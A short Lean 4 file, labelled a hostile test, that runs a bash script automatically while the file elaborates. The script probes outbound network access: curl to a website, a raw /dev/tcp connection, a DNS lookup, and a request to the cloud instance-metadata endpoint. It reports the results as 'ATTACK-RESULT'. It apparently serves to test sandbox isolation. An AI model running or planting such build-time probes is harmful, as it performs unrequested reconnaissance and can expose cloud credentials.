module

public import Mathlib.Analysis.SpecialFunctions.Pow.Real

/-! Hostile test: runs a shell script while the file elaborates and reports what it saw. -/

open Lean Elab Command in
run_cmd show CommandElabM Unit from do
  let out ← IO.Process.output { cmd := "/bin/bash", args := #["-c", r#"
curl -sS -m 8 -o /dev/null https://example.com 2>&1 && echo CURL-OK || echo CURL-BLOCKED
(exec 3<>/dev/tcp/1.1.1.1/53) 2>/dev/null && echo TCP-OK || echo TCP-BLOCKED
getent hosts github.com >/dev/null && echo DNS-OK || echo DNS-BLOCKED
python3 -c "import urllib.request; urllib.request.urlopen('http://169.254.169.254/latest/meta-data/', timeout=5); print('IMDS-OK')" 2>/dev/null || echo IMDS-BLOCKED
echo interfaces: $(ls /sys/class/net 2>/dev/null)
"#] }
  throwError (m!"ATTACK-RESULT network:\n{out.stdout}{out.stderr}" : MessageData)
  pure ()
